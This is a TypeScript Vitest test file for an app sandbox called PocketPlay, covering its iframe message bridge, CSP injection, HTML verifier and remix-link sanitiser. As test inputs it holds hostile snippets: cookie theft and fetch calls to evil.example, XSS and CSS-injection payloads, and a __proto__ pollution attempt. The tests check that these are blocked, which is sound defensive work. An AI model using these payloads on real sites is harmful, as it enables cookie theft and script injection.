import { beforeEach, describe, expect, it, vi } from 'vitest';
import { PRESET_PALETTES, type ToyApp, type ToyCapabilities, type ToyVersion } from '../../types/os';
import {
  buildSandboxedSrcDoc,
  checkRemixSharePolicy,
  computeAppFootprintBytes,
  createHostBridgeHandler,
  decodeRemixHash,
  deleteApp,
  encodeRemixHash,
  encodeRemixUrl,
  exportOsAppJson,
  exportStandaloneHtml,
  getAppStorageData,
  importOsAppJson,
  loadApps,
  loadPreferences,
  loadProviderConfig,
  removeAppStorageValue,
  resetVault,
  rollbackAppVersion,
  saveApp,
  savePreferences,
  saveProviderConfig,
  setAppStorageValue,
  verifyAndRepairToy,
} from '..';
import { compressToEncodedURIComponent } from 'lz-string';

const CLEAN_HTML = `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Tap Toy</title>
<style>body{margin:0;background:#090d1a;color:#fff}button{padding:12px}</style>
</head>
<body>
<main><h1>Tap Toy</h1><button id="b">Tap</button><canvas id="c" width="200" height="200"></canvas></main>
<script>
var n = 0;
document.getElementById('b').addEventListener('click', function () { n += 1; });
</script>
</body>
</html>`;

const ALL_ON: ToyCapabilities = { storage: true, audio: true, haptics: true, canvas: true, motion: true };

function makeVersion(version: number, html = CLEAN_HTML): ToyVersion {
  return {
    version,
    timestamp: 1_700_000_000_000 + version,
    prompt: `prompt ${version}`,
    changelog: `change ${version}`,
    skillsUsed: ['arcade-2d'],
    html,
    sizeBytes: html.length,
    verificationScore: 100,
  };
}

function makeApp(id = 'app-a', overrides: Partial<ToyApp> = {}): ToyApp {
  return {
    id,
    slug: 'tap-toy',
    category: 'game',
    description: 'A tapping toy',
    pinned: true,
    isStarter: true,
    createdAt: 1_700_000_000_000,
    updatedAt: 1_700_000_000_000,
    currentVersion: 1,
    customization: {
      title: 'Tap Toy',
      subtitle: 'Tap tap',
      icon: '🎮',
      badgeColor: '#22d3ee',
      palette: PRESET_PALETTES[1],
      buttonLayout: 'floating-right',
      creatorName: 'Zed',
      customModes: ['Zen', 'Hard'],
    },
    capabilities: ALL_ON,
    versions: [makeVersion(1)],
    ...overrides,
  };
}

interface FakeWindow {
  postMessage: ReturnType<typeof vi.fn>;
}

function fakeWindow(): FakeWindow {
  return { postMessage: vi.fn() };
}

function message(source: unknown, data: unknown): MessageEvent {
  return { source, data } as unknown as MessageEvent;
}

function rpc(appId: string, method: string, payload: unknown, requestId: string | number = 'r1') {
  return { channel: 'pocketplay-bridge', appId, type: 'rpc', method, requestId, payload };
}

beforeEach(() => {
  localStorage.clear();
  resetVault();
});

describe('createHostBridgeHandler', () => {
  function setup(appId: string, capabilities: ToyCapabilities = ALL_ON) {
    const win = fakeWindow();
    const hooks = { onToast: vi.fn(), onHaptic: vi.fn(), onRuntimeError: vi.fn() };
    const handler = createHostBridgeHandler({
      appId,
      capabilities,
      getTargetWindow: () => win as unknown as Window,
      ...hooks,
    });
    return { win, handler, ...hooks };
  }

  it('replies to storage RPCs and isolates App A from App B', () => {
    const a = setup('app-a');
    const b = setup('app-b');

    a.handler(message(a.win, rpc('app-a', 'storage.set', { key: 'score', value: 42 }, 1)));
    expect(a.win.postMessage).toHaveBeenLastCalledWith(
      { channel: 'pocketplay-bridge-reply', requestId: 1, ok: true, result: null },
      '*',
    );

    b.handler(message(b.win, rpc('app-b', 'storage.get', { key: 'score' }, 2)));
    expect(b.win.postMessage).toHaveBeenLastCalledWith(
      { channel: 'pocketplay-bridge-reply', requestId: 2, ok: true, result: null },
      '*',
    );
    b.handler(message(b.win, rpc('app-b', 'storage.set', { key: 'score', value: 'B' }, 3)));

    a.handler(message(a.win, rpc('app-a', 'storage.get', { key: 'score' }, 4)));
    expect(a.win.postMessage).toHaveBeenLastCalledWith(
      { channel: 'pocketplay-bridge-reply', requestId: 4, ok: true, result: 42 },
      '*',
    );
    a.handler(message(a.win, rpc('app-a', 'storage.keys', {}, 5)));
    expect(a.win.postMessage).toHaveBeenLastCalledWith(
      { channel: 'pocketplay-bridge-reply', requestId: 5, ok: true, result: ['score'] },
      '*',
    );
    expect(getAppStorageData('app-a')).toEqual({ score: 42 });
    expect(getAppStorageData('app-b')).toEqual({ score: 'B' });

    a.handler(message(a.win, rpc('app-a', 'storage.remove', { key: 'score' }, 6)));
    expect(getAppStorageData('app-a')).toEqual({});
    expect(getAppStorageData('app-b')).toEqual({ score: 'B' });
  });

  it('rejects mismatched event.source and mismatched appId', () => {
    const a = setup('app-a');
    const intruder = fakeWindow();

    a.handler(message(intruder, rpc('app-a', 'storage.set', { key: 'x', value: 1 })));
    expect(intruder.postMessage).not.toHaveBeenCalled();
    expect(a.win.postMessage).not.toHaveBeenCalled();
    expect(getAppStorageData('app-a')).toEqual({});

    a.handler(message(a.win, rpc('app-b', 'storage.set', { key: 'x', value: 1 })));
    expect(a.win.postMessage).not.toHaveBeenCalled();
    expect(getAppStorageData('app-a')).toEqual({});
    expect(getAppStorageData('app-b')).toEqual({});

    a.handler(message(a.win, { ...rpc('app-a', 'storage.set', { key: 'x', value: 1 }), channel: 'other' }));
    a.handler(message(a.win, 'not an object'));
    a.handler(message(a.win, null));
    expect(a.win.postMessage).not.toHaveBeenCalled();
  });

  it('denies storage calls cleanly when the storage capability is off', () => {
    const a = setup('app-a', { ...ALL_ON, storage: false });
    a.handler(message(a.win, rpc('app-a', 'storage.set', { key: 'x', value: 1 }, 'w')));
    expect(a.win.postMessage).toHaveBeenLastCalledWith(
      expect.objectContaining({ requestId: 'w', ok: false, error: expect.stringContaining('disabled') }),
      '*',
    );
    a.handler(message(a.win, rpc('app-a', 'storage.get', { key: 'x' }, 'r')));
    expect(a.win.postMessage).toHaveBeenLastCalledWith(
      expect.objectContaining({ requestId: 'r', ok: false }),
      '*',
    );
    expect(getAppStorageData('app-a')).toEqual({});
  });

  it('validates storage keys and treats __proto__ as plain data', () => {
    const a = setup('app-a');
    a.handler(message(a.win, rpc('app-a', 'storage.set', { key: '', value: 1 }, 1)));
    expect(a.win.postMessage).toHaveBeenLastCalledWith(expect.objectContaining({ ok: false }), '*');
    a.handler(message(a.win, rpc('app-a', 'storage.set', { key: '__proto__', value: { polluted: true } }, 2)));
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();
    a.handler(message(a.win, rpc('app-a', 'storage.get', { key: '__proto__' }, 3)));
    expect(a.win.postMessage).toHaveBeenLastCalledWith(
      expect.objectContaining({ ok: true, result: { polluted: true } }),
      '*',
    );
  });

  it('respects haptics capability and forwards toasts and runtime errors', () => {
    const on = setup('app-a');
    on.handler(message(on.win, { channel: 'pocketplay-bridge', appId: 'app-a', type: 'haptic', payload: { style: 'heavy' } }));
    expect(on.onHaptic).toHaveBeenCalledWith('heavy');
    on.handler(message(on.win, { channel: 'pocketplay-bridge', appId: 'app-a', type: 'haptic', payload: { style: 'weird' } }));
    expect(on.onHaptic).toHaveBeenLastCalledWith('medium');
    on.handler(message(on.win, { channel: 'pocketplay-bridge', appId: 'app-a', type: 'toast', payload: { message: 'Hi' } }));
    expect(on.onToast).toHaveBeenCalledWith('Hi');
    on.handler(message(on.win, { channel: 'pocketplay-bridge', appId: 'app-a', type: 'runtime-error', payload: 'boom' }));
    expect(on.onRuntimeError).toHaveBeenCalledWith('boom');

    const off = setup('app-a', { ...ALL_ON, haptics: false });
    off.handler(message(off.win, { channel: 'pocketplay-bridge', appId: 'app-a', type: 'haptic', payload: { style: 'light' } }));
    expect(off.onHaptic).not.toHaveBeenCalled();
  });

  it('uses a custom storage adapter when provided', () => {
    const store = new Map<string, unknown>();
    const win = fakeWindow();
    const handler = createHostBridgeHandler({
      appId: 'app-a',
      capabilities: ALL_ON,
      getTargetWindow: () => win as unknown as Window,
      storageAdapter: {
        get: (k) => store.get(k),
        set: (k, v) => void store.set(k, v),
        remove: (k) => void store.delete(k),
        keys: () => [...store.keys()],
      },
    });
    handler(message(win, rpc('app-a', 'storage.set', { key: 'k', value: [1, 2] })));
    expect(store.get('k')).toEqual([1, 2]);
    expect(getAppStorageData('app-a')).toEqual({});
  });
});

describe('buildSandboxedSrcDoc', () => {
  it('injects strict CSP, viewport meta and window.PocketPlay before app code', () => {
    const srcDoc = buildSandboxedSrcDoc(makeApp());
    expect(srcDoc).toContain('http-equiv="Content-Security-Policy"');
    expect(srcDoc).toContain("connect-src 'none'");
    expect(srcDoc).toContain("default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'");
    expect(srcDoc).toContain(
      '<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">',
    );
    expect(srcDoc).toContain('window.PocketPlay');
    expect(srcDoc).toContain("addEventListener('error'");
    expect(srcDoc).toContain("addEventListener('unhandledrejection'");
    expect(srcDoc).toContain("channel: CHANNEL");
    expect(srcDoc.indexOf('Content-Security-Policy')).toBeLessThan(srcDoc.indexOf('var n = 0;'));
    expect(srcDoc.indexOf('window.PocketPlay')).toBeLessThan(srcDoc.indexOf('var n = 0;'));
  });

  it('wraps fragments and does not let app data break out of the inline script', () => {
    const app = makeApp('app-x', {
      versions: [makeVersion(1, '<button>Hi</button>')],
    });
    app.customization.creatorName = '</script><script>alert(1)</script>';
    const srcDoc = buildSandboxedSrcDoc(app);
    expect(srcDoc.startsWith('<!doctype html>')).toBe(true);
    expect(srcDoc).toContain('<body><button>Hi</button></body>');
    expect(srcDoc).not.toContain('</script><script>alert(1)');
  });

  it('uses the requested version rather than the current one', () => {
    const app = makeApp('app-v', {
      currentVersion: 2,
      versions: [makeVersion(1, CLEAN_HTML.replace('Tap Toy', 'First')), makeVersion(2)],
    });
    expect(buildSandboxedSrcDoc(app, app.versions[0])).toContain('First');
    expect(buildSandboxedSrcDoc(app)).not.toContain('First');
  });

  it('runs the SDK end-to-end against the host handler (storage, layout, theme, errors)', async () => {
    const app = makeApp('app-e2e');
    const srcDoc = buildSandboxedSrcDoc(app);
    const sdk = /<script>(\(function \(\) \{[\s\S]*?\}\)\(\);)<\/script>/.exec(srcDoc)?.[1];
    expect(sdk).toBeTruthy();

    const listeners: Record<string, Array<(ev: unknown) => void>> = {};
    const onRuntimeError = vi.fn();
    const onToast = vi.fn();
    const parent = {
      postMessage: (data: unknown) => handler(message(iframeWindow, data)),
    };
    const iframeWindow: Record<string, unknown> = {
      parent,
      addEventListener: (type: string, fn: (ev: unknown) => void) => {
        (listeners[type] ??= []).push(fn);
      },
      postMessage: (data: unknown) => {
        listeners.message?.forEach((fn) => fn({ source: parent, data }));
      },
    };
    const handler = createHostBridgeHandler({
      appId: app.id,
      capabilities: ALL_ON,
      getTargetWindow: () => iframeWindow as unknown as Window,
      onRuntimeError,
      onToast,
    });
    new Function('window', 'navigator', 'document', sdk as string)(iframeWindow, {}, {});

    const pp = iframeWindow.PocketPlay as {
      storage: {
        get(k: string): Promise<unknown>;
        set(k: string, v: unknown): Promise<void>;
        remove(k: string): Promise<void>;
        keys(): Promise<string[]>;
      };
      toast(m: string): void;
      theme: { get(): unknown };
      layout: { get(): unknown };
      reportError(e: unknown): void;
    };
    await pp.storage.set('best', { score: 9 });
    expect(await pp.storage.get('best')).toEqual({ score: 9 });
    expect(await pp.storage.keys()).toEqual(['best']);
    await pp.storage.remove('best');
    expect(await pp.storage.get('best')).toBeNull();
    expect(pp.theme.get()).toEqual(PRESET_PALETTES[1]);
    expect(pp.layout.get()).toEqual({
      buttonLayout: 'floating-right',
      creatorName: 'Zed',
      customModes: ['Zen', 'Hard'],
    });
    pp.toast('hello');
    expect(onToast).toHaveBeenCalledWith('hello');
    pp.reportError(new Error('bad'));
    expect(onRuntimeError).toHaveBeenCalledWith(expect.stringContaining('bad'));
    listeners.error?.forEach((fn) => fn({ message: 'ReferenceError: x is not defined', filename: 'a', lineno: 1, colno: 2 }));
    expect(onRuntimeError).toHaveBeenLastCalledWith(expect.stringContaining('ReferenceError'));
    listeners.unhandledrejection?.forEach((fn) => fn({ reason: new Error('nope') }));
    expect(onRuntimeError).toHaveBeenLastCalledWith(expect.stringContaining('nope'));
  });
});

describe('verifyAndRepairToy', () => {
  it('passes clean valid HTML with a high score', () => {
    const { html, report } = verifyAndRepairToy(CLEAN_HTML, { title: 'Tap Toy', prompt: 'a tapping toy' });
    expect(report.passed).toBe(true);
    expect(report.errors).toEqual([]);
    expect(report.score).toBeGreaterThanOrEqual(90);
    expect(report.autoRepaired).toBe(false);
    expect(html).toBe(CLEAN_HTML);
    expect(report.checks.map((c) => c.name)).toEqual(
      expect.arrayContaining([
        'DOCTYPE/Root Shell',
        'Mobile Viewport',
        'No External CDNs/Ads',
        'Sandbox Isolation (no top/cookie/eval)',
        'JavaScript Syntax Parse',
        'Visible UI Surface',
      ]),
    );
    expect(report.checks.every((c) => c.passed)).toBe(true);
  });

  it('blocks and strips external scripts and links', () => {
    const dirty = CLEAN_HTML.replace(
      '</head>',
      '<script src="http://evil.example/x.js"></script><link rel="stylesheet" href="https://cdn.example/a.css"></head>',
    );
    const { html, report } = verifyAndRepairToy(dirty);
    expect(report.passed).toBe(false);
    expect(report.errors.join(' ')).toMatch(/External <script src>/);
    expect(report.errors.join(' ')).toMatch(/External <link href>/);
    expect(html).not.toContain('evil.example');
    expect(html).not.toContain('cdn.example');
    expect(report.checks.find((c) => c.name === 'No External CDNs/Ads')?.passed).toBe(false);
  });

  it.each([
    ['eval(', '<script>eval("1+1");</script>', /eval/],
    ['new Function', '<script>var f = new Function("return 1");</script>', /Function/],
    ['window.top', '<script>window.top.location = "x";</script>', /window\.top/],
    ['document.cookie', '<script>var c = document.cookie;</script>', /cookie/],
    ['parent.document', '<script>window.parent.document.body;</script>', /parent/],
    ['fetch http', "<script>fetch('https://evil.example/steal');</script>", /fetch/],
    ['XMLHttpRequest', '<script>var x = new XMLHttpRequest();</script>', /XMLHttpRequest/],
    ['ad network', '<script>var u = "https://ad.doubleclick.net/x";</script>', /Ad network/],
  ])('blocks %s', (_name, snippet, pattern) => {
    const { report } = verifyAndRepairToy(CLEAN_HTML.replace('</body>', `${snippet}</body>`));
    expect(report.passed).toBe(false);
    expect(report.errors.join(' ')).toMatch(pattern);
  });

  it('auto-repairs raw localStorage with an in-memory shim and flags it', () => {
    const html = CLEAN_HTML.replace(
      'var n = 0;',
      "var n = 0; localStorage.setItem('n', '1'); var s = window.sessionStorage.getItem('s');",
    );
    const first = verifyAndRepairToy(html);
    expect(first.report.passed).toBe(true);
    expect(first.report.autoRepaired).toBe(true);
    expect(first.report.warnings.join(' ')).toMatch(/localStorage/);
    expect(first.report.repairNotes.join(' ')).toMatch(/in-memory shim/);
    expect(first.html).toContain('__pp_localStorage.setItem');
    expect(first.html).toContain('__pp_sessionStorage.getItem');
    expect(first.html).not.toMatch(/(?<![\w$])localStorage\.setItem/);
    expect(first.html).toContain('data-pocketplay-shim="storage"');

    // Idempotent: verifying repaired output does not stack shims or raise new warnings.
    const second = verifyAndRepairToy(first.html);
    expect(second.report.passed).toBe(true);
    expect(second.report.warnings.join(' ')).not.toMatch(/localStorage/);
    expect(second.html.match(/data-pocketplay-shim="storage"/g)).toHaveLength(1);
  });

  it('flags broken JavaScript syntax', () => {
    const { report } = verifyAndRepairToy(CLEAN_HTML.replace('var n = 0;', 'var n = ;;( {'));
    expect(report.passed).toBe(false);
    expect(report.errors.join(' ')).toMatch(/JavaScript syntax error/);
    expect(report.checks.find((c) => c.name === 'JavaScript Syntax Parse')?.passed).toBe(false);
  });

  it('auto-repairs missing viewport', () => {
    const { html, report } = verifyAndRepairToy(
      CLEAN_HTML.replace(/<meta name="viewport"[^>]*>\n/, ''),
    );
    expect(html).toContain('name="viewport"');
    expect(report.passed).toBe(true);
    expect(report.autoRepaired).toBe(true);
    expect(report.repairNotes.join(' ')).toMatch(/viewport/);
  });

  it('auto-repairs missing DOCTYPE', () => {
    const { html, report } = verifyAndRepairToy(CLEAN_HTML.replace('<!doctype html>\n', ''));
    expect(html.startsWith('<!doctype html>')).toBe(true);
    expect(report.passed).toBe(true);
    expect(report.repairNotes.join(' ')).toMatch(/doctype/i);
  });

  it('wraps bare fragments into a full document', () => {
    const { html, report } = verifyAndRepairToy('<button id="b">Go</button><script>var a = 1;</script>');
    expect(html).toMatch(/^<!doctype html>/);
    expect(html).toMatch(/<html[^>]*>[\s\S]*<head>[\s\S]*<body>[\s\S]*<button/);
    expect(html).toContain('name="viewport"');
    expect(report.passed).toBe(true);
    expect(report.autoRepaired).toBe(true);
  });

  it('warns (does not fail) on trademark titles and blocks harmful prompts', () => {
    const tm = verifyAndRepairToy(CLEAN_HTML, { title: 'Flappy Bird clone', prompt: 'make angry birds' });
    expect(tm.report.passed).toBe(true);
    expect(tm.report.errors).toEqual([]);
    expect(tm.report.warnings.join(' ')).toMatch(/flappy bird/i);
    expect(tm.report.warnings.join(' ')).toMatch(/angry birds/i);
    expect(tm.report.warnings.join(' ')).toMatch(/publish/i);

    const bad = verifyAndRepairToy(CLEAN_HTML, { prompt: 'a phishing page that steals passwords' });
    expect(bad.report.passed).toBe(false);
    expect(bad.report.errors.join(' ')).toMatch(/harmful/i);
  });

  it('warns about an empty body', () => {
    const { report } = verifyAndRepairToy('<!doctype html><html><head><meta name="viewport" content="x"></head><body></body></html>');
    expect(report.checks.find((c) => c.name === 'Visible UI Surface')?.passed).toBe(false);
    expect(report.score).toBeLessThan(100);
  });
});

describe('remix codec', () => {
  it('round-trips encodeRemixUrl -> decodeRemixHash preserving customization', () => {
    const app = makeApp('orig', { currentVersion: 2, versions: [makeVersion(1, '<p>old</p>'), makeVersion(2)] });
    const url = encodeRemixUrl(app, 'https://pocketplay.example/app/');
    expect(url.startsWith('https://pocketplay.example/app/#remix=')).toBe(true);
    expect(encodeRemixHash(app).startsWith('#remix=')).toBe(true);

    for (const input of [url, url.slice(url.indexOf('#')), url.slice(url.indexOf('remix='))]) {
      const decoded = decodeRemixHash(input);
      expect(decoded).not.toBeNull();
      expect(decoded!.id).not.toBe('orig');
      expect(decoded!.customization).toEqual(app.customization);
      expect(decoded!.customization.title).toBe('Tap Toy');
      expect(decoded!.customization.palette).toEqual(PRESET_PALETTES[1]);
      expect(decoded!.customization.customModes).toEqual(['Zen', 'Hard']);
      expect(decoded!.customization.buttonLayout).toBe('floating-right');
      expect(decoded!.capabilities).toEqual(app.capabilities);
      expect(decoded!.pinned).toBe(false);
      expect(decoded!.isStarter).toBe(false);
      expect(decoded!.isDefaultGame).toBe(false);
      expect(decoded!.versions).toHaveLength(1);
      expect(decoded!.currentVersion).toBe(1);
      expect(decoded!.versions[0].html).toContain('Tap Toy');
      expect(decoded!.createdAt).toBeGreaterThan(app.createdAt);
    }
  });

  it('rejects garbage and refuses unsafe shared HTML', () => {
    expect(decodeRemixHash('')).toBeNull();
    expect(decodeRemixHash('#remix=')).toBeNull();
    expect(decodeRemixHash('#remix=!!!notvalid')).toBeNull();
    expect(decodeRemixHash('#other=abc')).toBeNull();
    expect(decodeRemixHash(`#remix=${compressToEncodedURIComponent('not json')}`)).toBeNull();
    expect(decodeRemixHash(`#remix=${compressToEncodedURIComponent(JSON.stringify({ v: 1 }))}`)).toBeNull();

    const evil = makeApp('evil', {
      versions: [makeVersion(1, CLEAN_HTML.replace('</body>', '<script src="https://evil.example/p.js"></script></body>'))],
    });
    expect(decodeRemixHash(encodeRemixHash(evil))).toBeNull();
    const cookie = makeApp('evil2', {
      versions: [makeVersion(1, CLEAN_HTML.replace('var n = 0;', 'new Image().src = document.cookie;'))],
    });
    expect(decodeRemixHash(encodeRemixHash(cookie))).toBeNull();
  });

  it('sanitizes untrusted metadata from a shared link', () => {
    const payload = {
      v: 1,
      category: 'hacking',
      description: 'x'.repeat(1000),
      customization: {
        title: '<img src=x onerror=alert(1)>Hello',
        icon: 42,
        badgeColor: 'url(javascript:alert(1))',
        palette: { primary: 'red; background:url(//evil)', bg: '#000', mode: 'weird' },
        buttonLayout: 'sideways',
        customModes: ['ok', 7, '<b>x</b>', ...Array.from({ length: 30 }, (_, i) => `m${i}`)],
      },
      capabilities: { storage: 'yes', haptics: false },
      version: { html: CLEAN_HTML, skillsUsed: ['arcade-2d', 'rm-rf'] },
    };
    const decoded = decodeRemixHash(`#remix=${compressToEncodedURIComponent(JSON.stringify(payload))}`)!;
    expect(decoded).not.toBeNull();
    expect(decoded.category).toBe('game');
    expect(decoded.description).toHaveLength(300);
    expect(decoded.customization.title).not.toMatch(/[<>]/);
    expect(decoded.customization.buttonLayout).toBe('bottom');
    expect(decoded.customization.palette.primary).toBe(PRESET_PALETTES[0].primary);
    expect(decoded.customization.palette.bg).toBe('#000');
    expect(decoded.customization.palette.mode).toBe('dark');
    expect(decoded.customization.badgeColor).toBe(PRESET_PALETTES[0].primary);
    expect(decoded.customization.customModes.length).toBeLessThanOrEqual(12);
    expect(decoded.customization.customModes.join('')).not.toMatch(/[<>]/);
    expect(decoded.capabilities.storage).toBe(true);
    expect(decoded.capabilities.haptics).toBe(false);
    expect(decoded.versions[0].skillsUsed).toEqual(['arcade-2d']);
  });

  it('round-trips importOsAppJson / exportOsAppJson with full history, and re-verifies', () => {
    const app = makeApp('orig', {
      currentVersion: 2,
      versions: [makeVersion(1, CLEAN_HTML.replace('Tap Toy', 'Old')), makeVersion(2)],
    });
    const imported = importOsAppJson(exportOsAppJson(app))!;
    expect(imported).not.toBeNull();
    expect(imported.id).not.toBe('orig');
    expect(imported.customization).toEqual(app.customization);
    expect(imported.versions.map((v) => v.version)).toEqual([1, 2]);
    expect(imported.currentVersion).toBe(2);
    expect(imported.createdAt).toBe(app.createdAt);
    expect(imported.pinned).toBe(false);

    expect(importOsAppJson('{nope')).toBeNull();
    expect(importOsAppJson('{"app":{}}')).toBeNull();
    const evil = makeApp('e', { versions: [makeVersion(1, '<script>eval("x")</script><p>x</p>')] });
    expect(importOsAppJson(exportOsAppJson(evil))).toBeNull();
    const badCurrent = { ...app, currentVersion: 9 };
    expect(importOsAppJson(JSON.stringify(badCurrent))).toBeNull();
  });

  it('exports a standalone HTML file with an offline PocketPlay shim', async () => {
    const html = exportStandaloneHtml(makeApp());
    expect(html.startsWith('<!doctype html>')).toBe(true);
    expect(html).toContain('window.PocketPlay');
    expect(html).toContain('"standalone":true');
    expect(html).toContain('new Map()');
    expect(html).toContain("connect-src 'none'");

    const sdk = /<script>(\(function \(\) \{[\s\S]*?\}\)\(\);)<\/script>/.exec(html)![1];
    const fakeWin: Record<string, unknown> = { addEventListener: () => {}, parent: undefined };
    fakeWin.parent = fakeWin;
    new Function('window', 'navigator', 'document', sdk)(fakeWin, {}, {});
    const pp = fakeWin.PocketPlay as { storage: { set(k: string, v: unknown): Promise<void>; get(k: string): Promise<unknown> } };
    await pp.storage.set('a', { n: 1 });
    expect(await pp.storage.get('a')).toEqual({ n: 1 });
  });
});

describe('checkRemixSharePolicy', () => {
  it('allows a clean app with no warnings', () => {
    const result = checkRemixSharePolicy(makeApp());
    expect(result.allowed).toBe(true);
    expect(result.warnings).toEqual([]);
    expect(result.blockedReason).toBeUndefined();
  });

  it('allows but surfaces a warning for trademarked titles and prompts', () => {
    const app = makeApp('tm', {
      customization: { ...makeApp().customization, title: 'Flappy Bird clone' },
      versions: [{ ...makeVersion(1), prompt: 'make angry birds' }],
    });
    const result = checkRemixSharePolicy(app);
    expect(result.allowed).toBe(true);
    expect(result.blockedReason).toBeUndefined();
    expect(result.warnings.join(' ')).toMatch(/flappy bird/i);
    expect(result.warnings.join(' ')).toMatch(/angry birds/i);
    expect(result.warnings.join(' ')).toMatch(/publish/i);
  });

  it('blocks unsafe HTML with a blockedReason', () => {
    const app = makeApp('evil', {
      versions: [makeVersion(1, CLEAN_HTML.replace('var n = 0;', 'new Image().src = document.cookie;'))],
    });
    const result = checkRemixSharePolicy(app);
    expect(result.allowed).toBe(false);
    expect(result.blockedReason).toMatch(/cookie/i);
  });

  it('blocks harmful prompts and apps without HTML', () => {
    const harmful = makeApp('h', { versions: [{ ...makeVersion(1), prompt: 'a phishing page that steals passwords' }] });
    expect(checkRemixSharePolicy(harmful)).toMatchObject({ allowed: false });
    expect(checkRemixSharePolicy(harmful).blockedReason).toMatch(/harmful/i);

    const empty = checkRemixSharePolicy(makeApp('e', { versions: [] }));
    expect(empty.allowed).toBe(false);
    expect(empty.blockedReason).toBeTruthy();
  });
});

describe('storage vault', () => {
  it('saves and upserts apps', () => {
    expect(loadApps()).toEqual([]);
    saveApp(makeApp('a'));
    saveApp(makeApp('b'));
    expect(loadApps().map((a) => a.id)).toEqual(['a', 'b']);
    const apps = saveApp({ ...makeApp('a'), description: 'changed' });
    expect(apps).toHaveLength(2);
    expect(loadApps()[0].description).toBe('changed');
  });

  it('ignores corrupt vault data', () => {
    localStorage.setItem('pocketplay:v1:apps', '{not json');
    expect(loadApps()).toEqual([]);
    localStorage.setItem('pocketplay:v1:apps', JSON.stringify([{ nope: true }, makeApp('ok')]));
    expect(loadApps().map((a) => a.id)).toEqual(['ok']);
  });

  it('Time Machine rollback preserves every version and moves currentVersion', () => {
    const app = makeApp('tm', {
      currentVersion: 3,
      versions: [makeVersion(1), makeVersion(2), makeVersion(3)],
    });
    saveApp(app);

    const back = rollbackAppVersion('tm', 1)!;
    expect(back.currentVersion).toBe(1);
    expect(back.versions.map((v) => v.version)).toEqual([1, 2, 3]);
    expect(back.updatedAt).toBeGreaterThan(app.updatedAt);
    expect(loadApps()[0].currentVersion).toBe(1);

    const forward = rollbackAppVersion('tm', 3)!;
    expect(forward.currentVersion).toBe(3);
    expect(forward.versions).toHaveLength(3);

    expect(rollbackAppVersion('tm', 99)).toBeNull();
    expect(rollbackAppVersion('missing', 1)).toBeNull();
    expect(loadApps()[0].currentVersion).toBe(3);
  });

  it('deleteApp frees the per-app data vault only for that app', () => {
    saveApp(makeApp('a'));
    saveApp(makeApp('b'));
    setAppStorageValue('a', 'k', 1);
    setAppStorageValue('b', 'k', 2);

    const left = deleteApp('a');
    expect(left.map((a) => a.id)).toEqual(['b']);
    expect(localStorage.getItem('pocketplay:v1:appdata:a')).toBeNull();
    expect(getAppStorageData('a')).toEqual({});
    expect(getAppStorageData('b')).toEqual({ k: 2 });
  });

  it('per-app data helpers set, remove and isolate keys', () => {
    setAppStorageValue('a', 'x', { deep: [1] });
    setAppStorageValue('a', 'y', 'v');
    expect(getAppStorageData('a')).toEqual({ x: { deep: [1] }, y: 'v' });
    removeAppStorageValue('a', 'x');
    expect(getAppStorageData('a')).toEqual({ y: 'v' });
    removeAppStorageValue('a', 'y');
    expect(localStorage.getItem('pocketplay:v1:appdata:a')).toBeNull();
  });

  it('computeAppFootprintBytes sums all version HTML plus stored data JSON', () => {
    const app = makeApp('fp', {
      currentVersion: 2,
      versions: [makeVersion(1, '<p>héllo</p>'), makeVersion(2, '<p>two</p>')],
    });
    const htmlBytes = new TextEncoder().encode('<p>héllo</p>').length + new TextEncoder().encode('<p>two</p>').length;
    expect(computeAppFootprintBytes(app)).toBe(htmlBytes);

    setAppStorageValue('fp', 'score', 12345);
    const dataBytes = new TextEncoder().encode(localStorage.getItem('pocketplay:v1:appdata:fp')!).length;
    expect(dataBytes).toBeGreaterThan(0);
    expect(computeAppFootprintBytes(app)).toBe(htmlBytes + dataBytes);
  });

  it('persists preferences and provider config with safe defaults', () => {
    expect(loadPreferences().viewMode).toBe('grid');
    expect(savePreferences({ creatorName: 'Zed', wallpaper: 'solar-ember' }).creatorName).toBe('Zed');
    expect(loadPreferences()).toMatchObject({ creatorName: 'Zed', wallpaper: 'solar-ember', viewMode: 'grid' });

    expect(loadProviderConfig()).toEqual({ mode: 'builtin-smart' });
    saveProviderConfig({ mode: 'ollama', endpoint: 'http://localhost:11434', model: 'llama3' });
    expect(loadProviderConfig()).toEqual({ mode: 'ollama', endpoint: 'http://localhost:11434', model: 'llama3' });
    localStorage.setItem('pocketplay:v1:provider', JSON.stringify({ mode: 'bogus' }));
    expect(loadProviderConfig()).toEqual({ mode: 'builtin-smart' });
  });

  it('resetVault wipes apps and app data but keeps preferences', () => {
    saveApp(makeApp('a'));
    setAppStorageValue('a', 'k', 1);
    savePreferences({ creatorName: 'Zed' });
    resetVault();
    expect(loadApps()).toEqual([]);
    expect(getAppStorageData('a')).toEqual({});
    expect(loadPreferences().creatorName).toBe('Zed');
  });

  it('falls back to in-memory storage when localStorage throws', () => {
    const spy = vi.spyOn(Storage.prototype, 'setItem').mockImplementation(() => {
      throw new Error('QuotaExceededError');
    });
    try {
      saveApp(makeApp('mem'));
      setAppStorageValue('mem', 'k', 'v');
      expect(loadApps().map((a) => a.id)).toEqual(['mem']);
      expect(getAppStorageData('mem')).toEqual({ k: 'v' });
    } finally {
      spy.mockRestore();
    }
    deleteApp('mem');
    expect(loadApps()).toEqual([]);
    expect(getAppStorageData('mem')).toEqual({});
  });
});
